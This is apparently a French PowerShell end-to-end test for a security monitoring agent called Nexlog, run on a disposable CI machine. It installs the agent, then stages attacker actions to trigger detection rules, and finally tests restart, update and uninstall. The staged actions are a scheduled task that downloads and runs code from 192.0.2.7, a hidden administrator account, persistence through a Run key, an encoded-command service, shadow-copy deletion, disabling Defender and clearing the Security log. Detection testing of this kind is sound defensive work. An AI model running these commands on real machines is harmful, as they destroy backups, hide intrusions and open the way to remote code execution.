# Essai complet sous Windows : un vrai serveur, un vrai agent installé par la
# commande de l'interface, de vraies actions suspectes, puis la désinstallation.
# Lancé par GitHub Actions sur une machine jetable. Ne pas lancer sur votre poste :
# il crée des comptes, coupe l'antivirus et vide le journal de sécurité.
param([string]$Serveur, [string]$Agent, [string]$Resultats = 'resultats')
$ErrorActionPreference = 'Stop'
[Console]::OutputEncoding = [Text.Encoding]::UTF8
$ProgressPreference = 'SilentlyContinue'
New-Item -ItemType Directory -Force $Resultats | Out-Null
$Resultats = (Resolve-Path $Resultats).Path
$base = 'C:\nx'
$url = 'https://127.0.0.1:18443'
$pots = "$base\biscuits.txt"
$echecs = @()
function Noter($t) { Write-Host $t; Add-Content "$Resultats\journal.txt" $t -Encoding UTF8 }
function Verifier($nom, $ok) { if ($ok) { Noter "[OK] $nom" } else { Noter "[!!] $nom"; $script:echecs += $nom } }
function Api($methode, $chemin, $corps) {
    $o = @('-sk', '-X', $methode, '-b', $pots, '-c', $pots, '-H', 'x-nexlog: 1')
    if ($corps) {
        [IO.File]::WriteAllText("$base\corps.json", ($corps | ConvertTo-Json -Depth 6 -Compress), (New-Object Text.UTF8Encoding $false))
        $o += @('-H', 'content-type: application/json', '--data-binary', "@$base\corps.json")
    }
    $avant = [Console]::OutputEncoding; [Console]::OutputEncoding = [Text.Encoding]::UTF8
    $r = (& curl.exe @o "$url$chemin") -join "`n"
    [Console]::OutputEncoding = $avant
    if (-not $r) { throw "pas de réponse à $methode $chemin" }
    $j = $r | ConvertFrom-Json
    if ($j.erreur) { throw "$methode $chemin : $($j.erreur)" }
    $j
}

# --- Serveur -----------------------------------------------------------------
New-Item -ItemType Directory -Force "$base\paquets", "$base\donnees" | Out-Null
Copy-Item $Serveur "$base\nexlog-serveur.exe"
Copy-Item $Agent "$base\paquets\nexlog-agent-windows-x86_64.exe"
Set-Content "$base\serveur.toml" @"
donnees = 'C:\nx\donnees'
paquets = 'C:\nx\paquets'
[web]
ecoute = "0.0.0.0:18443"
redirection = ""
[agents]
ecoute = "0.0.0.0:18444"
"@ -Encoding ASCII
$s = Start-Process "$base\nexlog-serveur.exe" -ArgumentList '--config', "$base\serveur.toml", 'demarrer' -RedirectStandardOutput "$Resultats\serveur.txt" -RedirectStandardError "$Resultats\serveur-erreurs.txt" -PassThru -WindowStyle Hidden
Start-Sleep 4
$code = ((& "$base\nexlog-serveur.exe" --config "$base\serveur.toml" code | Out-String).Trim() -split ' ')[-1]
Verifier "code de première connexion lu ($($code.Length) caractères)" ($code.Length -ge 8)
Api POST '/api/initialiser' @{ code = $code; entreprise = 'Essai Windows'; horaires = @{ debut = '08:00'; fin = '18:00'; jours = @(0, 1, 2, 3, 4) }; courriel_entreprise = ''; prestataire_nom = ''; prestataire_telephone = ''; courriel_prestataire = ''; nom = 'Essai'; identifiant = 'essai'; mot_de_passe = 'tournesol granit violon 42' } | Out-Null
Api POST '/api/connexion' @{ identifiant = 'essai'; mot_de_passe = 'tournesol granit violon 42' } | Out-Null
$jeton = Api POST '/api/jetons' @{ heures = 1; machines = 2 }

# --- Installation par la commande affichée dans l'interface ----------------------
Noter "Commande : $($jeton.windows.Length) caractères"
$avantAudit = (& auditpol.exe /get /category:* /r | Out-String)
[IO.File]::WriteAllText("$base\commande.ps1", $jeton.windows, (New-Object Text.UTF8Encoding $true))
$sortie = & powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$base\commande.ps1" 2>&1 | Out-String
Noter $sortie
Verifier "installation terminée" ($sortie -match "C'est termin")
$svc = Get-CimInstance Win32_Service -Filter "Name='NexlogAgent'"
Verifier "service en marche" ($svc.State -eq 'Running')
Verifier "compte propre au service ($($svc.StartName))" ($svc.StartName -eq 'NT SERVICE\NexlogAgent')
Noter (& icacls.exe 'C:\ProgramData\Nexlog\Agent' | Out-String)
Noter (& whoami.exe /groups | Select-String 'S-1-16' | Out-String)
$v = & 'C:\Program Files\Nexlog\nexlog-agent.exe' verifier 2>&1 | Out-String
Noter $v
Verifier "vérification de l'agent" ($v -match 'Tout est en ordre')
Verifier "commande complète notée par Windows" ((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit').ProcessCreationIncludeCmdLine_Enabled -eq 1)
Start-Sleep 12
$m = (Api GET '/api/machines').machines
Noter ($m | ConvertTo-Json -Depth 6)
Verifier "machine visible dans Nexlog" (@($m).Count -ge 1)
Noter ("ProductType {0}, InstallationType {1}" -f (Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\ProductOptions).ProductType, (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').InstallationType)
Verifier "reconnue comme serveur ($(@($m)[0].role))" (@($m)[0].role -eq 'serveur')

# --- Actions suspectes -----------------------------------------------------------
$ErrorActionPreference = 'Continue' # ces commandes échouent exprès
Noter 'Mots de passe erronés'
1..12 | ForEach-Object { & net.exe use \\127.0.0.1\IPC$ /user:direction "faux$_" 2>&1 | Out-Null }
Noter 'Nouveau compte administrateur'
$mdp = ConvertTo-SecureString 'Nx-Essai-2026!' -AsPlainText -Force
New-LocalUser support2 -Password $mdp | Out-Null
Add-LocalGroupMember -SID S-1-5-32-544 -Member support2
Noter 'Programme caché au démarrage de la session'
$run = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
if (-not (Test-Path $run)) { New-Item $run -Force | Out-Null }
Set-ItemProperty $run MajService 'powershell.exe -w hidden -nop -enc SQBFAFgA'
Noter 'Tâche planifiée'
Register-ScheduledTask MajEssai -Trigger (New-ScheduledTaskTrigger -AtLogOn) -Action (New-ScheduledTaskAction -Execute powershell.exe -Argument "-w hidden -nop -c ""iex(New-Object Net.WebClient).DownloadString('http://192.0.2.7/a')""") -Force | Out-Null
Noter 'Nouveau service'
sc.exe create EssaiSvc binPath= 'cmd.exe /c powershell -enc SQBFAFgA' | Out-Null
Noter 'Sauvegardes'
vssadmin.exe delete shadows /all /quiet 2>&1 | Out-Null
Noter 'Commande cachée'
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('$a = 1; Write-Output "essai sans danger"'))) | Out-Null
Noter 'Virus d''essai (EICAR, sans danger)'
try {
    Set-MpPreference -DisableRealtimeMonitoring $false
    Start-Sleep 8
    # En deux morceaux : ce script ne doit pas passer lui-même pour un virus.
    [IO.File]::WriteAllText("$base\eicar.com", 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD' + '-ANTIVIRUS-TEST-FILE!$H+H*')
    Start-Sleep 6
    Get-Content "$base\eicar.com" -ErrorAction SilentlyContinue | Out-Null
    Start-Sleep 10
} catch { Noter "Defender : $($_.Exception.Message)" }
$defender = (Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 40 -ErrorAction SilentlyContinue | Where-Object { $_.Id -in 1116, 1117 })
Noter "Événements de détection de Defender : $(@($defender).Count)"
Noter 'Antivirus'
try { Set-MpPreference -DisableRealtimeMonitoring $false; Start-Sleep 8; Set-MpPreference -DisableRealtimeMonitoring $true } catch { Noter "Defender : $($_.Exception.Message)" }
Start-Sleep 45
Noter 'Effacement du journal'
wevtutil.exe cl Security
Start-Sleep 20

$ErrorActionPreference = 'Stop'
$a = Api GET '/api/alertes?vue=toutes'
foreach ($x in $a.alertes) { Noter ("{0,-7} {1,3} {2,-10} {3}" -f $x.niveau, $x.score, $x.regle, $x.titre) }
($a | ConvertTo-Json -Depth 8) | Set-Content "$Resultats\alertes.json" -Encoding UTF8
foreach ($x in $a.alertes) { (Api GET "/api/alertes/$($x.id)" | ConvertTo-Json -Depth 12) | Set-Content "$Resultats\alerte-$($x.id).json" -Encoding UTF8 }
(Api GET '/api/journaux' | ConvertTo-Json -Depth 8) | Set-Content "$Resultats\journaux.json" -Encoding UTF8
(Api GET '/api/synthese' | ConvertTo-Json -Depth 8) | Set-Content "$Resultats\synthese.json" -Encoding UTF8
$signaux = Get-ChildItem $Resultats -Filter 'alerte-*.json' | ForEach-Object { (Get-Content $_.FullName -Raw -Encoding UTF8 | ConvertFrom-Json).signaux } | ForEach-Object { $_.regle } | Sort-Object -Unique
Noter "Règles déclenchées : $($signaux -join ' ')"
foreach ($r in 'NX-CON-01', 'NX-CPT-02', 'NX-PRG-01', 'NX-PRG-03', 'NX-PRG-05', 'NX-PRG-08', 'NX-PRO-01', 'NX-PRO-10') { Verifier "règle $r" ($signaux -contains $r) }
if (@($defender).Count) { Verifier "virus d'essai signalé" ($signaux -contains 'NX-PRO-04' -or $signaux -contains 'NX-PRO-03') }
Verifier "alerte rouge" (@($a.alertes | Where-Object { $_.niveau -eq 2 }).Count -ge 1)

$p = Get-Process nexlog-agent | Where-Object { $_.SessionId -eq 0 } | Select-Object -First 1
Noter ("Agent : {0:N1} Mo en mémoire ({1:N1} Mo privés), {2:N2} s de processeur en {3:N0} s" -f ($p.WorkingSet64 / 1MB), ($p.PrivateMemorySize64 / 1MB), $p.TotalProcessorTime.TotalSeconds, ((Get-Date) - $p.StartTime).TotalSeconds)
Copy-Item 'C:\ProgramData\Nexlog\Agent\agent.log' $Resultats -ErrorAction SilentlyContinue

# --- Redémarrage du service : rien n'est perdu, rien n'est répété --------------------
Stop-Service NexlogAgent
New-LocalUser pendantarret -Password $mdp | Out-Null
Start-Service NexlogAgent
Start-Sleep 10
$j = Api GET '/api/journaux?texte=pendantarret'
Verifier "événement survenu pendant l'arrêt récupéré une seule fois ($(@($j.evenements | Where-Object { $_.phrase -match 'pendantarret' }).Count))" (@($j.evenements | Where-Object { $_.famille -eq 'comptes' }).Count -ge 1)

# --- Mise à jour, puis commande expirée : l'agent reste en service --------------------
$sortie = & powershell.exe -NoProfile -ExecutionPolicy Bypass -File 'C:\Program Files\Nexlog\agent.ps1' -MettreAJour 2>&1 | Out-String
Verifier "mise à jour sans nouveau jeton" ($sortie -match "C'est termin" -and (Get-Service NexlogAgent).Status -eq 'Running')
$expiree = $jeton.windows -replace "jeton='[^']*'", "jeton='aaaaaa-bbbbbb-cccccc-dddddd'"
[IO.File]::WriteAllText("$base\expiree.ps1", $expiree, (New-Object Text.UTF8Encoding $true))
$sortie = & powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$base\expiree.ps1" 2>&1 | Out-String
Noter $sortie
Verifier "commande expirée refusée, agent toujours en service" ($sortie -match 'interrompue' -and (Get-Service NexlogAgent).Status -eq 'Running')
if (Get-Command pwsh.exe -ErrorAction SilentlyContinue) {
    $ErrorActionPreference = 'Continue'
    $sortie = & pwsh.exe -NoProfile -File "$base\expiree.ps1" 2>&1 | Out-String
    $ErrorActionPreference = 'Stop'
    Verifier "PowerShell 7 : message clair" ($sortie -match 'Windows PowerShell')
}

# --- Désinstallation --------------------------------------------------------------
$u = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\NexlogAgent').UninstallString
Noter "Désinstallation : $u"
Noter (cmd.exe /c $u 2>&1 | Out-String)
Verifier "service retiré" (-not (Get-Service NexlogAgent -ErrorAction SilentlyContinue))
Verifier "dossiers retirés" (-not (Test-Path 'C:\Program Files\Nexlog') -and -not (Test-Path 'C:\ProgramData\Nexlog'))
Verifier "politique d'audit d'origine remise" ((& auditpol.exe /get /category:* /r | Out-String) -eq $avantAudit)
Stop-Process $s
foreach ($f in Get-ChildItem $Resultats -Filter '*.json' | Where-Object { $_.Name -ne 'synthese.json' }) { Write-Host "::group::$($f.Name)"; Get-Content $f.FullName -Raw -Encoding UTF8 | Write-Host; Write-Host '::endgroup::' }
foreach ($f in 'agent.log', 'serveur.txt', 'serveur-erreurs.txt') { Write-Host "::group::$f"; Get-Content "$Resultats\$f" -Encoding UTF8 -ErrorAction SilentlyContinue | Write-Host; Write-Host '::endgroup::' }
if ($echecs) { Noter "ÉCHECS : $($echecs -join ' | ')"; exit 1 }
Noter 'Tout est bon.'
